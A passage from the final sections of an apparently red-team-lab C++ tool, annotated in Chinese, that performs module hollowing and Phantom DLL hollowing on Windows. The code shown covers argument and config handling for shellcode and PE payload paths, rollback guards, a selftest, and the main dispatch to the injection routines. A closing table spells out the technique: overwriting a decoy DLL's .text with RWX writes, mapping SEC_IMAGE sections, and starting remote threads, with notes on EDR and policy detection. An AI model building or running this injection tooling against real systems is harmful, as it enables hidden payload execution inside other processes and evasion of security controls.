            return static_cast<DWORD>(v);
        };
        if (a == "--help") { usage(); std::exit(0); }
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--inspect-only") o.inspectOnly = true;
        else if (a == "--lab-owned") o.labOwned = true;
        else if (a == "--restore") o.restoreAfterCall = true;
        else if (a == "--unmap") o.unmapAfterCall = true;
        // 配置路径与日志级别记录来源标记，供四层合并判断是否覆盖环境/JSON/宏
        else if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLogLevel = true; }
        // 三个路径覆盖项分别记录来源标记，未给时由 JSON/环境/默认宏补齐
        else if (a == "--decoy") { o.decoyDll = need("--decoy"); o.cliDecoy = true; }
        else if (a == "--shellcode") { o.shellcodeFile = need("--shellcode"); o.cliShell = true; }
        else if (a == "--payload-pe") { o.payloadPe = need("--payload-pe"); o.cliPe = true; }
        // PID 与等待窗口：PID 显式来源标记用于非自检模式的必填校验
        else if (a == "--pid") { o.targetPid = parseU32Arg("--pid", 0, 0xFFFFFFFF); o.cliPid = true; }
        else if (a == "--wait-ms") { o.waitMs = parseU32Arg("--wait-ms", 0, kMaxWaitMs); }
        // 枚举选项当场校验，避免拼写错误静默落到默认分支
        else if (a == "--mode") {
            o.mode = need("--mode");
            if (o.mode != "module" && o.mode != "phantom")
                throw CardError(1, "E_ARG", "--mode must be module|phantom");
        } else if (a == "--payload") {
            o.payloadKind = need("--payload");
            if (o.payloadKind != "shellcode" && o.payloadKind != "pe")
                throw CardError(1, "E_ARG", "--payload must be shellcode|pe");
        } else if (a == "--export") { o.exportName = need("--export"); }
        else throw CardError(1, "E_ARG", "unknown argument: " + a);
    }
    return o;
}
```

条件：见卡头前提；本段只读 argv 与内存，不读配置文件、不打开目标、不写内存；`--help` 直接退出 0，其他非法参数由 `main` 记 `fatal` 并返回退出码 1。

检测/噪声：参数解析阶段无系统副作用；`--help` 只在操作端 stdout 输出帮助文本，不产生 `stderr` JSONL 日志或目标侧事件。

### 15. 四层配置合并、字段校验与环境变量注入

本段实现 `envNonEmpty`、`validateConfig` 与 `loadConfig`：按 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` 定位并读取 JSON（≤1 MiB、拒绝 BOM、UTF-8 校验、严格解析、未知字段记名），再按 `命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏` 合并 5 个占位符字段；`validateConfig` 校验枚举、路径格式、导出名字符集、模式组合、显式 PID 与 `--lab-owned`；最后设置日志阈值并输出 `config.loaded` 摘要。

```cpp
// 模块镂空与PhantomDLL.cpp 第 15/17 段：四层配置合并、字段校验与环境变量注入
// envNonEmpty：读取指定环境变量；未设置或空串返回空串（空值视为未设置，允许下层 JSON/默认值继续生效）。
std::string envNonEmpty(const char* name) {
    const char* v = std::getenv(name);
    return (v && *v) ? std::string(v) : std::string();
}
// validateConfig：校验合并后的运行配置；失败抛 CardError(1,"E_ARG")。
// 规则：日志级别枚举；诱饵 DLL 路径 ≤260 且以 .dll 结尾；shellcode/PE 路径 1–260；导出名 1–128 且字符集受控；
// 模式/载荷枚举；--selftest 与 --inspect-only 互斥；--restore/--unmap 不与检查模式同用；--unmap 仅 phantom；
// 非自检必须显式提供 PID 且不为 0/4/自身；写模式必须 --lab-owned。
void validateConfig(const Config& c) {
    if (c.selftest && c.inspectOnly)
        throw CardError(1, "E_ARG", "--selftest and --inspect-only are mutually exclusive");
    if (levelOf(c.logLevel.c_str()) < 0)
        throw CardError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    // 诱饵 DLL 路径必须非空、不超过 260 字符并以 .dll 结尾（忽略大小写）
    std::string lowerDll = lowerAscii(c.decoyDll);
    if (c.decoyDll.empty() || c.decoyDll.size() > 260 || lowerDll.size() < 4 ||
        lowerDll.compare(lowerDll.size() - 4, 4, ".dll") != 0)
        throw CardError(1, "E_ARG", "decoy_dll must be a .dll path of 1..260 chars");
    // 载荷路径占位符均须在 D02 path 长度范围内；实际存在与内容在运行阶段检查
    if (c.shellcodeFile.empty() || c.shellcodeFile.size() > 260)
        throw CardError(1, "E_ARG", "shellcode_file path must be 1..260 chars");
    if (c.payloadPe.empty() || c.payloadPe.size() > 260)
        throw CardError(1, "E_ARG", "payload_pe path must be 1..260 chars");
    // 导出名长度与字符集：允许 C++ 修饰名常见符号，拒绝空白与路径分隔符
    if (c.exportName.empty() || c.exportName.size() > 128)
        throw CardError(1, "E_ARG", "export name must be 1..128 chars");
    for (char ch : c.exportName) {
        if (!(std::isalnum(static_cast<unsigned char>(ch)) || ch == '_' || ch == '@' || ch == '?' || ch == '$' || ch == '.' || ch == '-'))
            throw CardError(1, "E_ARG", "export name contains invalid character");
    }
    // 模式、载荷类型与选项组合校验
    if (c.mode != "module" && c.mode != "phantom") throw CardError(1, "E_ARG", "mode must be module|phantom");
    if (c.payloadKind != "shellcode" && c.payloadKind != "pe") throw CardError(1, "E_ARG", "payload kind must be shellcode|pe");
    if (c.inspectOnly && (c.restoreAfterCall || c.unmapAfterCall))
        throw CardError(1, "E_ARG", "--restore/--unmap are not valid with --inspect-only");
    if (c.unmapAfterCall && c.mode != "phantom")
        throw CardError(1, "E_ARG", "--unmap requires --mode phantom");
    // 非自检模式：PID 必须显式提供且避开 0/4/自身；写模式还需 --lab-owned
    if (!c.selftest) {
        if (!c.pidExplicit) throw CardError(1, "E_ARG", "target_pid must be provided explicitly via --pid, CSKF_TARGET_PID or config");
        if (c.targetPid == 0 || c.targetPid == 4 || c.targetPid == GetCurrentProcessId())
            throw CardError(1, "E_ARG", "target_pid 0/4/self is refused");
        if (!c.inspectOnly && !c.labOwned) throw CardError(1, "E_ARG", "--lab-owned is required for write modes");
    }
}
// loadConfig：完成四层配置合并、读取与校验，返回 Config，并设置 g_logLevel、输出 config.* 日志。
// 失败分支：显式配置缺失/数值非法/字段格式非法 E_ARG(1)；拒绝访问 E_PERM(4)；JSON 语法/编码/重复键 E_JSON(3)；类型不符/环境数字解析失败 E_VERIFY(3)。
Config loadConfig(const Options& o) {
    // 路径优先级：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT；前两者视为显式指定，缺失即 E_ARG
    bool explicitCfg = o.explicitConfig; bool defaultMissing = false;
    std::wstring cfgPath;
    if (!o.configPath.empty()) cfgPath = toWide(o.configPath);
    else {
        std::string envCfg = envNonEmpty("CSKF_CONFIG");
        if (!envCfg.empty()) { explicitCfg = true; cfgPath = toWide(envCfg); }
        else cfgPath = toWide(CSKF_CONFIG_DEFAULT);
    }
    // 以只读共享方式打开配置；默认文件缺失跳过 JSON 层，显式指定缺失、拒绝访问与其他失败分别归类
    std::vector<BYTE> cfgBytes; bool loaded = false;
    HANDLE hf = CreateFileW(cfgPath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hf == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (explicitCfg) throw CardError(1, "E_ARG", "explicit config not found");
            defaultMissing = true;
        } else if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
        else throw CardError(2, "E_INTERNAL", "config open failed: " + winErr(e));
    } else {
        // 分块读取并限制 1 MiB；读失败先关句柄再分类抛错
        BYTE buf[4096]; DWORD got = 0;
        for (;;) {
            if (!ReadFile(hf, buf, sizeof(buf), &got, nullptr)) {
                DWORD e = GetLastError(); CloseHandle(hf);
                if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied");
                throw CardError(2, "E_INTERNAL", "config read failed: " + winErr(e));
            }
            if (got == 0) break;
            if (cfgBytes.size() + got > kMaxCfgBytes) { CloseHandle(hf); throw CardError(3, "E_JSON", "config exceeds 1 MiB"); }
            cfgBytes.insert(cfgBytes.end(), buf, buf + got);
        }
        CloseHandle(hf); loaded = true;
    }
    // 解析 JSON 层：BOM/UTF-8/空文件/语法/重复键/尾随内容归 E_JSON；类型归 E_VERIFY；数值归 E_ARG
    std::string cfgText;
    MiniJson mj(cfgText);
    if (loaded) {
        if (cfgBytes.size() >= 3 && cfgBytes[0] == 0xEF && cfgBytes[1] == 0xBB && cfgBytes[2] == 0xBF)
            throw CardError(3, "E_JSON", "config contains UTF-8 BOM");
        cfgText.assign(reinterpret_cast<const char*>(cfgBytes.data()), cfgBytes.size());
        if (!validUtf8(cfgText)) throw CardError(3, "E_JSON", "config is not valid UTF-8");
        bool blank = true;
        for (char ch : cfgText) if (!std::isspace(static_cast<unsigned char>(ch))) { blank = false; break; }
        if (blank) throw CardError(3, "E_JSON", "config is empty");
        // MiniJson 持有 cfgText 引用（引用成员禁止拷贝赋值），故直接在 mj 上解析，完成前保持 cfgText 不变
        if (!mj.parse()) throw CardError(3, "E_JSON", "config JSON syntax error or trailing content");
        // 先区分语法错误与字段语义错误：类型不符 E_VERIFY，target_pid 负数/小数/溢出 E_ARG
        if (mj.badType) throw CardError(3, "E_VERIFY", "config field type mismatch");
        if (mj.badValue) throw CardError(1, "E_ARG", "target_pid must be a decimal uint32 in JSON");
    }
    // 组装运行配置：模式/载荷/导出/等待/开关复制自 CLI，占位符字段按四层顺序合并
    Config c;
    c.mode = o.mode; c.payloadKind = o.payloadKind; c.exportName = o.exportName; c.waitMs = o.waitMs;
    c.selftest = o.selftest; c.inspectOnly = o.inspectOnly; c.labOwned = o.labOwned;
    c.restoreAfterCall = o.restoreAfterCall; c.unmapAfterCall = o.unmapAfterCall; c.jsonLoaded = loaded;
    // target_pid：命令行 > CSKF_TARGET_PID > JSON target_pid > 宏默认；记录是否显式来源
    if (o.cliPid) { c.targetPid = o.targetPid; c.pidExplicit = true; }
    else {
        std::string envPid = envNonEmpty("CSKF_TARGET_PID");
        if (!envPid.empty()) {
            UINT64 v = 0;
            if (!parseU64(envPid.c_str(), v)) throw CardError(3, "E_VERIFY", "CSKF_TARGET_PID is not decimal");
            if (v > 0xFFFFFFFFULL) throw CardError(1, "E_ARG", "CSKF_TARGET_PID out of range");
            c.targetPid = static_cast<DWORD>(v); c.pidExplicit = true;
        } else if (mj.hasPid) { c.targetPid = static_cast<DWORD>(mj.pidVal); c.pidExplicit = true; }
        else c.targetPid = CSKF_TARGET_PID_DEFAULT;
    }
    // 字符串字段通用合并 lambda：命令行显式值 > 非空环境变量 > JSON 字段 > 编译期默认宏
    auto pickString = [&](const char* envName, bool cliSet, const std::string& cliVal,
                          bool jsonHas, const std::string& jsonVal, const char* def) -> std::string {
        if (cliSet) return cliVal;
        std::string ev = envNonEmpty(envName);
        if (!ev.empty()) return ev;
        if (jsonHas) return jsonVal;
        return def;
    };
    c.decoyDll = pickString("CSKF_DECOY_DLL", o.cliDecoy, o.decoyDll, mj.hasDll, mj.dllVal, CSKF_DECOY_DLL_DEFAULT);
    c.shellcodeFile = pickString("CSKF_SHELLCODE_FILE", o.cliShell, o.shellcodeFile, mj.hasShell, mj.shellVal, CSKF_SHELLCODE_FILE_DEFAULT);
    c.payloadPe = pickString("CSKF_PAYLOAD_PE", o.cliPe, o.payloadPe, mj.hasPe, mj.peVal, CSKF_PAYLOAD_PE_DEFAULT);
    c.logLevel = pickString("CSKF_LOG_LEVEL", o.cliLogLevel, o.logLevel, mj.hasLevel, mj.levelVal, CSKF_LOG_LEVEL_DEFAULT);
    // 合并完成后统一校验；失败抛错由 main 记 fatal（此时日志阈值仍为默认 INFO，ERROR 必输出）
    validateConfig(c);
    // 校验通过后设置日志阈值，再输出默认配置缺失与未知字段 WARN，最后记配置摘要（不含路径正文与值内容）
    g_logLevel = levelOf(c.logLevel.c_str());
    if (defaultMissing) emitLog(2, "WARN", "config.default_missing", 1, "default config missing; defaults used");
    for (const auto& key : mj.unknownKeys) emitLog(2, "WARN", "config.unknown_field", 0, "unknown config field ignored: " + key);
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: pid=" + std::to_string(c.targetPid) + " mode=" + c.mode + " payload=" + c.payloadKind +
            " export=" + c.exportName + " log_level=" + c.logLevel + " json_loaded=" + (loaded ? "1" : "0"));
    return c;
}
```

条件：见卡头前提；本段只读 `--config`/`CSKF_CONFIG` 指定的 JSON 文件与环境变量，不修改环境变量、不写配置文件；`<CONFIG_FILE>` 路径与 PID 等只用于本进程内存中的 `Config` 与日志摘要，测试临时配置用后删除。

检测/噪声：配置加载可能产生操作端普通文件读与 `stderr` 自产日志（`config.default_missing`/`config.unknown_field`/`config.loaded`）；未知字段只记键名不记值，日志不输出配置正文或环境变量原值。

### 16. 失败回滚守卫与离线自检

本段实现 `rollbackAll` 与 `LabGuard`：写模式任何异常退出作用域时，按“恢复原字节与 RX 保护 → 远线程 `FreeLibraryW`（变体 A 已加载时）→ `NtUnmapViewOfSection`（变体 B 已映射时）”顺序回收，并记 `rollback.done` 三位结果；`restorePatchBytes` 抛出的异常在回滚内捕获转成 `rollback.error` WARN，绝不在析构中二次抛出。`runSelftest` 离线校验 SHA-256 已知向量、合成 x64 PE 解析与 RVA 换算、严格 JSON 五分支、UTF-8 与 uint64 溢出拒绝，全程不触碰目标进程。

```cpp
// 模块镂空与PhantomDLL.cpp 第 16/17 段：失败回滚守卫与离线自检
// rollbackAll：失败路径统一回收目标内改动：恢复覆写字节/保护 → 卸载本卡加载的模块 → 解除节映射；无输入、无返回值且不抛异常。
// 逐项结果记入 rollback.done 的 patch_restored/module_unloaded/view_unmapped 位，任一位为 0 时提示销毁靶进程或恢复快照。
void rollbackAll() {
    bool patchOk = true, moduleOk = true, viewOk = true;
    // 1) 已覆写代码区：尝试写回原字节与 RX 保护；抛出的 CardError 转成 rollback.error 并继续后续回收
    if (g_patchApplied && g_hProc) {
        try { restorePatchBytes(); patchOk = !g_patchApplied; }
        catch (const CardError& e) {
            patchOk = false;
            emitLog(3, "WARN", "rollback.error", 3, "patch restore failed",
                    (std::string(e.shortCode) + ": " + e.detail).c_str());
        }
    }
    // 2) 变体 A 已加载模块：远线程 FreeLibraryW 收回引用；失败时保留标志并置 moduleOk=false
    if (g_loadedByUs && g_modHandle && g_hProc) {
        if (remoteFreeLibrary(g_hProc, reinterpret_cast<HMODULE>(g_modHandle))) {
            g_loadedByUs = false; g_modHandle = nullptr;
        } else moduleOk = false;
    }
    // 3) 变体 B 已映射视图：NtUnmapViewOfSection 解除映射；失败记 WARN 并置 viewOk=false
    if (g_viewAlive && g_viewBase && g_hProc && g_pfnNtUnmapViewOfSection) {
        LONG st = g_pfnNtUnmapViewOfSection(g_hProc, g_viewBase);
        if (ntSuccess(st)) { g_viewAlive = false; viewOk = true; }
        else {
            viewOk = false;
            emitLog(2, "WARN", "phantom.unmap_failed", 0, "NtUnmapViewOfSection failed during rollback: " + ntStatusText(st));
        }
    }
    // 关闭可能残留的节句柄（正常路径映射后已关闭，此处仅兜底）
    if (g_hSection) { CloseHandle(g_hSection); g_hSection = nullptr; }
    // 汇总回滚结果：三项均成功 rc=0，否则 rc=3 提示目标可能残留半修改状态
    emitLog(2, "WARN", "rollback.done", patchOk && moduleOk && viewOk ? 0 : 3,
            std::string("guard rollback: patch_restored=") + (patchOk ? "1" : "0") +
            " module_unloaded=" + (moduleOk ? "1" : "0") + " view_unmapped=" + (viewOk ? "1" : "0"));
}
// LabGuard：写模式作用域守卫；dismissed=true 表示正常结束并有意保留/已显式收尾，否则析构调用 rollbackAll。
struct LabGuard {
    bool dismissed = false;
    ~LabGuard() { if (!dismissed) rollbackAll(); }
};
// selftestRequire：自检断言助手；失败抛 CardError(3,"E_VERIFY")，保证 --selftest 非 0 退出而非静默继续。
void selftestRequire(bool cond, const char* what) {
    if (!cond) throw CardError(3, "E_VERIFY", std::string("selftest failed: ") + what);
}
// runSelftest：离线验证摘要、PE 解析/换算、严格 JSON 字段提取/重复键/类型/数值分支、UTF-8 与 uint64 解析；
// 不打开目标、不读写目标内存、不创建节/线程/文件；全部通过向 stdout 输出一行摘要并返回 0，失败抛 E_VERIFY(3)。
int runSelftest() {
    emitLog(1, "INFO", "selftest.begin", 0, "offline selftest begin (no target process touched)");
    // 1) SHA-256("abc") 标准测试向量，确认 BCrypt 输出 64 位小写十六进制与 NIST 向量一致
    const char* abc = "abc";
    std::string hash = sha256Hex(reinterpret_cast<const BYTE*>(abc), 3);
    selftestRequire(hash == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", "sha256 abc vector");
    // 2) 合成最小 x64 PE：DOS 头(0x00)+NT 头(0x40)+1 个 .text 节（RVA 0x1000、文件偏移 0x400、大小 0x100）
    std::vector<BYTE> pe(0x800, 0);
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(pe.data());
    dos->e_magic = IMAGE_DOS_SIGNATURE; dos->e_lfanew = 0x40;
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(pe.data() + 0x40);
    nt->Signature = IMAGE_NT_SIGNATURE;
    nt->FileHeader.Machine = IMAGE_FILE_MACHINE_AMD64;
    nt->FileHeader.NumberOfSections = 1;
    nt->FileHeader.SizeOfOptionalHeader = sizeof(IMAGE_OPTIONAL_HEADER64);
    nt->OptionalHeader.Magic = IMAGE_NT_OPTIONAL_HDR64_MAGIC;
    nt->OptionalHeader.SizeOfImage = 0x3000;
    nt->OptionalHeader.AddressOfEntryPoint = 0x1010;
    nt->OptionalHeader.NumberOfRvaAndSizes = 16;
    // 节表位于可选头之后；写入节名 .text、RVA、虚拟大小与文件原始偏移/大小
    auto* sec = reinterpret_cast<IMAGE_SECTION_HEADER*>(reinterpret_cast<BYTE*>(&nt->OptionalHeader) + nt->FileHeader.SizeOfOptionalHeader);
    std::memcpy(sec->Name, ".text", 5);
    sec->VirtualAddress = 0x1000; sec->Misc.VirtualSize = 0x100;
    sec->PointerToRawData = 0x400; sec->SizeOfRawData = 0x100;
    PeInfo pi; std::string why;
    selftestRequire(parsePeBuffer(pe, pi, why), "synthetic PE parse");
    // 核对解析出的映像大小、入口与 .text 字段，并验证 RVA 换算与越界拒绝
    selftestRequire(pi.sizeOfImage == 0x3000 && pi.entryRva == 0x1010 && pi.textRva == 0x1000 && pi.textVirtSize == 0x100, "PE metadata");
    size_t off = 0;
    selftestRequire(peRvaToOffset(pi, 0x1010, pe.size(), off) && off == 0x410, "PE rva mapping");
    selftestRequire(!peRvaToOffset(pi, 0x1500, pe.size(), off), "PE rva outside section rejected");
    // 3) MiniJson：合法配置提取 5 字段；重复键、类型不符、负数与小数分别命中语法失败、badType、badValue
    std::string good = "{\"target_pid\":4321,\"decoy_dll\":\"C:\\\\lab\\\\app\\\\decoy.dll\","
                       "\"shellcode_file\":\"./payload/shellcode.bin\",\"payload_pe\":\"./payload/demo.exe\","
                       "\"log_level\":\"INFO\"}";
    MiniJson mj(good);
    selftestRequire(mj.parse() && !mj.badType && !mj.badValue && mj.hasPid && mj.pidVal == 4321 && mj.hasDll &&
                   mj.hasShell && mj.hasPe && mj.hasLevel && mj.levelVal == "INFO", "json field extraction");
    std::string dup = "{\"a\":1,\"a\":2}";
    MiniJson mjDup(dup);
    selftestRequire(!mjDup.parse(), "json duplicate key rejected");
    std::string badT = "{\"target_pid\":\"4321\"}";
    MiniJson mjT(badT);
    selftestRequire(mjT.parse() && mjT.badType, "json type mismatch flagged");
    std::string badV = "{\"target_pid\":-1}";
    MiniJson mjV(badV);
    selftestRequire(mjV.parse() && mjV.badValue, "json negative pid flagged");
    std::string badF = "{\"target_pid\":12.5}";
    MiniJson mjF(badF);
    selftestRequire(mjF.parse() && mjF.badValue, "json fractional pid flagged");
    // 4) UTF-8 校验拒绝过长编码；uint64 解析接受最大值并拒绝溢出
    selftestRequire(!validUtf8(std::string("\xC0\xAF", 2)) && validUtf8("ok"), "utf8 overlong sequence rejected");
    UINT64 v = 0;
    selftestRequire(parseU64("18446744073709551615", v) && v == UINT64_MAX, "u64 max accepted");
    UINT64 v2 = 0;
    selftestRequire(!parseU64("18446744073709551616", v2), "u64 overflow rejected");
    // 全部断言通过：stdout 输出固定摘要，供调用方按字段对照，并记 selftest.ok
    std::printf("selftest ok: sha256=1 pe_parse=1 rva_map=1 json_parse=1 json_dup_reject=1 json_type=1 "
                "json_value=1 utf8=1 u64=1 no_target_touch=1\n");
    emitLog(1, "INFO", "selftest.ok", 0, "offline selftest passed; no target process touched");
    return 0;
}
```

条件：见卡头前提；`rollbackAll` 依赖回滚全局句柄 `g_hProc` 在守卫析构前仍有效（`run` 中 `HandleCloser` 在 `LabGuard` 之前声明，析构顺序相反）；`runSelftest` 只使用本进程内存与 CPU，不要求管理员权限、不读目标 PID。

检测/噪声：`rollbackAll` 仅在失败路径触发，产生与主流程相同的页保护翻转/写回/`FreeLibraryW`/`NtUnmapViewOfSection` 事件并记 `rollback.done`；`--selftest` 无文件、进程、内存、网络或目标侧遥测，仅写 `stderr` 日志与 `stdout` 摘要。

### 17. 主流程编排与 main 异常兜底

本段实现 `HandleCloser`、`run` 与 `main`：`run` 检查 x64 构建与 4 KiB 页，解析命令行并合并配置，自检直接返回；写/检查模式先读并解析磁盘诱饵 DLL，写模式再装载载荷、解析 ntdll；随后以最小权限打开目标并按模式分派——`--inspect-only` 只读检查模块、来源与 `.text` 哈希，写模式在 `LabGuard` 保护下调用 `runModuleHollow` 或 `runPhantomHollow`。`main` 分层捕获 `CardError`、标准异常与未知异常，输出 `fatal` 日志并返回 D02 退出码。

```cpp
// 模块镂空与PhantomDLL.cpp 第 17/17 段：主流程编排与 main 异常兜底
// HandleCloser：作用域结束关闭目标进程句柄，防止异常路径泄漏 HANDLE；不恢复内存，恢复由 LabGuard 负责。
struct HandleCloser {
    HANDLE h;
    ~HandleCloser() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
};
// run：主流程编排。输入 argc/argv，返回 0 表示自检通过、检查完成或写模式完成；失败抛 CardError 由 main 归类退出码。
// 顺序：平台/页大小检查 → parseArgs → loadConfig → selftest 分支 → 读/解析磁盘诱饵 DLL → 写模式装载载荷 → resolveNtdll →
// openTarget 安全预检 → 检查模式只读核对或写模式守卫内执行变体 A/B。
int run(int argc, char** argv) {
    SYSTEM_INFO si{};
    GetSystemInfo(&si);
#ifndef _WIN64
    // x64 结构、地址宽度与 PE 解析假设 64 位构建，32 位构建直接拒绝
    throw CardError(3, "E_VERIFY", "x64 build required");
#endif
    // .text 页保护范围与对齐计算假设 4096 字节页，页大小不同拒绝运行
    if (si.dwPageSize != 4096) throw CardError(3, "E_VERIFY", "page size must be 4096 for .text page math");
    Options o = parseArgs(argc, argv);
    Config c = loadConfig(o);
    // 离线自检：不打开目标、不读载荷文件、不创建节/线程
    if (c.selftest) return runSelftest();
    // 步骤 1：先读磁盘诱饵 DLL 并解析 x64 PE；文件缺失/拒绝/格式错误在触碰目标前失败
    auto decoyFile = readFileBounded(toWide(c.decoyDll), kMaxDllBytes, "decoy dll");
    PeInfo pe; std::string why;
    if (!parsePeBuffer(decoyFile, pe, why)) throw CardError(3, "E_VERIFY", "decoy dll invalid: " + why);
    emitLog(1, "INFO", "decoy.parsed", 0,
            "decoy dll parsed: text_rva=" + hexVal(pe.textRva) + " text_size=" + hexVal(pe.textVirtSize) +
            " entry=" + hexVal(pe.entryRva));
    // 步骤 2：写模式先装载自备载荷（避免打开目标后才发现载荷文件错误）；检查模式不读载荷
    Payload payload;
    if (!c.inspectOnly) payload = loadPayload(c);
    // 步骤 3：解析 ntdll 导出（变体 B 与校验对照都需要 NtQueryVirtualMemory 等接口）
    resolveNtdll();
    // 步骤 4：打开目标并做安全预检；HandleCloser 保证退出作用域时关闭句柄
    HANDLE h = openTarget(c.targetPid, !c.inspectOnly, c.labOwned);
    HandleCloser hc{h};
    g_hProc = h;
    // 只读检查模式：查找诱饵模块；未加载直接报 inspect.ok loaded=0，加载则核对来源与 .text 哈希，全程不写
    if (c.inspectOnly) {
        HMODULE mb = nullptr; DWORD ms = 0; std::wstring found;
        bool loaded = findRemoteModule(h, fullWidePath(toWide(c.decoyDll)), mb, ms, found);
        if (!loaded) {
            emitLog(1, "INFO", "inspect.ok", 0, "inspect finished: decoy module not loaded in target; no write performed");
            g_hProc = nullptr;
            return 0;
        }
        emitLog(1, "INFO", "module.loaded", 0,
                "decoy module already loaded: base=" + hexVal(reinterpret_cast<ULONGLONG>(mb)) + " size=" + hexVal(ms));
        verifyTextAndPath(h, reinterpret_cast<PVOID>(mb), pe, decoyFile, "inspect");
        emitLog(1, "INFO", "inspect.ok", 0, "inspect finished: decoy module loaded; no write performed");
        g_hProc = nullptr;
        return 0;
    }
    // 写模式：守卫覆盖模块加载、节映射、覆写与线程启动；任何异常退出都会触发 rollbackAll
    LabGuard guard;
    if (c.mode == "module") runModuleHollow(h, c, decoyFile, pe, payload);
    else runPhantomHollow(h, c, decoyFile, pe, payload);
    // 成功路径：按选项保留或已显式收尾，豁免守卫并解除 g_hProc 绑定，随后 HandleCloser 关闭进程句柄
    guard.dismissed = true;
    g_hProc = nullptr;
    return 0;
}
}  // namespace
// main：程序入口；调用 run 并分层捕获 CardError、std::exception 与未知异常，统一输出 fatal 日志并返回 D02 退出码 0–4。
// CardError 原样透传 code 与「shortCode: detail」；标准异常与未知异常归 E_INTERNAL(2)，不输出未知异常内容。
int main(int argc, char** argv) {
    // 业务逻辑集中在 run，main 只负责异常归类、日志与退出码
    try { return run(argc, argv); }
    catch (const CardError& e) {
        // 受控错误按自带退出码与短码输出 fatal，便于与预期失败分支表对照
        emitLog(3, "ERROR", "fatal", e.code, "aborted", (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常按 E_INTERNAL(2) 兜底；Rollback 守卫已在栈展开时执行
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不泄漏异常内容，同样按 E_INTERNAL(2) 返回
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```

条件：见卡头前提；`--selftest` 无需管理员权限与目标 PID；检查/写模式需目标 PID 显式提供、目标为同架构非关键自建进程，写模式须 `--lab-owned`；`run` 内 `HandleCloser` 先于 `LabGuard` 声明，异常展开时先回滚再关句柄。

检测/噪声：正常路径目标侧事件由第 12/13 段产生；`main` 的 `fatal` 日志按 `CardError` 的 code/shortCode 或 C++ 异常分类输出，不写载荷字节与凭据；`--help` 与 `--selftest` 不打开目标、不创建节、不创建目标线程。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法并退出，不读配置、不接触目标 | 0 | `E_OK` |
| `--selftest` | 只做内存内 SHA-256、合成 PE、JSON、UTF-8、uint64 断言，`stdout` 输出 `selftest ok: ...` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--inspect-only` 且诱饵 DLL 未加载 | 只读枚举模块，输出 `inspect.ok ... not loaded`，不写目标 | 0 | `E_OK` |
| `--inspect-only` 且诱饵 DLL 已加载 | 输出 `module.loaded`、`verify.path`、`verify.text ... equal=1`（未覆写时）与 `inspect.ok` | 0 | `E_OK`（`E_VERIFY` 仅在检查断言/PE 解析失败） |
| 变体 A 正常流程 | `LoadLibraryW` 远线程 → 枚举取基址 → 校验目标头 → 导出落点与前后对照 → `RWX` 覆写 → `RX`+Flush → `CreateRemoteThread` 调导出 | 0 | `E_OK`（`module.load_request`/`module.loaded`/`protect.rwx`/`write.ok`/`protect.restore`/`flush.ok`/`verify.text after equal=0`/`action.ok`） |
| 变体 B 正常流程 | `CreateFileW` → `NtCreateSection(SEC_IMAGE, PAGE_READONLY)` → `NtMapViewOfSection(ViewShare)` → 入口落点对照与覆写 → `NtCreateThreadEx` 入口 | 0 | `E_OK`（`phantom.section`/`phantom.mapped`/`verify.text before equal=1`/`verify.text after equal=0`/`thread.started`/`action.ok`） |
| `--restore`（变体 A）且线程结束 | 写回原字节、恢复 RX、刷新缓存，再 `FreeLibraryW` 收回本卡引用 | 0 | `E_OK`（`restore.bytes`/`module.unloaded`/`action.ok restored=1`） |
| `--restore`（变体 B）且线程结束 | 写回原字节并恢复 RX，保留映射视图；如同时 `--unmap` 再解除映射 | 0 | `E_OK`（`restore.bytes`/可选 `phantom.unmapped`） |
| 线程在 `--wait-ms` 内未结束 | 记 `thread.timeout` WARN，关闭线程句柄，保留改动；若指定 `--restore`/`--unmap` 则分别记 `restore.skipped`/`unmap.skipped` | 0 | `E_OK`（`thread.timeout`/`restore.skipped`/`unmap.skipped`） |
| `VirtualProtectEx` 对映像页被拒（`ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`，如 CIG/ACG/EDR 策略） | 在写载荷前失败，守卫尝试恢复保护；未实机验证 POLICY 组合 | 4 | `E_PERM`（`fatal`，`rollback.done` 可能伴随） |
| `VirtualProtectEx` 返回 `ERROR_INVALID_PARAMETER`、只读共享页/映射中途失效导致短写/短读或 `ERROR_PARTIAL_COPY` | 按校验失败退出并触发守卫回滚；目标已退出或模块被卸载时回滚位为 0 | 3 | `E_VERIFY`（`fatal`/`rollback.error`/`rollback.done`） |
| 导出函数未找到、转发导出、载荷超出 `.text`、目标内模块头与磁盘不符 | 在改保护前或在目标头校验阶段拒绝 | 3 | `E_VERIFY` |
| `LoadLibraryW` 返回 0 或目标加载后立刻卸载 | 退出并以守卫恢复已登记状态；若找不到模块无法安全 `FreeLibraryW` 时回滚 `module_unloaded=0` | 3 | `E_VERIFY`（`module.not_found`/`fatal`） |
